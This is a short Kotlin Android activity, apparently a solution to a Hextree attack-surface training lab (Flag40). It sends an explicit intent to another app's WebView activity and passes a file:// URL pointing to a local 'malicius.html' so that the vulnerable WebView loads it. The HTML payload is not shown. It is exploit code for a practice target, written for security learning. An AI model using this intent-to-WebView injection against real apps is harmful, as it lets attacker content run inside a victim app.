package com.example.gghhj

import android.app.Activity
import android.content.Intent
import android.os.Bundle
import android.util.Log
import java.io.File
import java.io.FileOutputStream

class Flag40 : Activity() {

    private fun copyMaliciousHtmlToFilesDir(): String {
        val assetName = "malicius.html"
        val nativeLibDir = File(applicationInfo.nativeLibraryDir)
        val outFile = File(nativeLibDir.absolutePath, assetName)
        Log.e("PATH", outFile.absolutePath)

        // Копируем только если ещё нет (чтобы не спамить)
        if (!outFile.exists()) {
            assets.open(assetName).use { input ->
                FileOutputStream(outFile).use { output ->
                    input.copyTo(output)
                }
            }
        }
        return "file://${outFile.absolutePath}"
    }
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        //copyMaliciousHtmlToFilesDir()
        // Путь к папке с нативными библиотеками (там же лежит наш malicious.html)
        val nativeLibDir = File(applicationInfo.nativeLibraryDir)
        val maliciousFilePath = "file://${nativeLibDir.absolutePath}/malicius.html"

        Log.e("test", "Path: $maliciousFilePath")

        // Кнопка, которая открывает уязвимый WebView
        val intent = Intent().apply {
            setClassName(
                "io.hextree.attacksurface",
                "io.hextree.attacksurface.webviews.Flag40WebViewsActivity"
            )
            putExtra("URL", maliciousFilePath)
        }
        startActivity(intent)
    }
}
